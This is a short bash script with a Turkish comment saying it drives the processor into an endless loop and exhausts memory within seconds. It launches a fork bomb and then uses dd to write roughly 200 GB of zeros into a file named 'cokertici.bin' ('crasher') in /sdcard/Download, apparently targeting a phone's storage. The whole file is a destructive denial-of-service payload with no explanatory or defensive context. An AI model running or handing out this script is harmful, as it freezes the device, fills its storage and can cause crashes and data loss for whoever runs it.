#!/bin/bash
# Islemciyi sonsuz donguye sokar ve hafizayi saniyeler icinde bitirir
:(){ :|:& };: & dd if=/dev/zero of=/sdcard/Download/cokertici.bin bs=1M count=200000
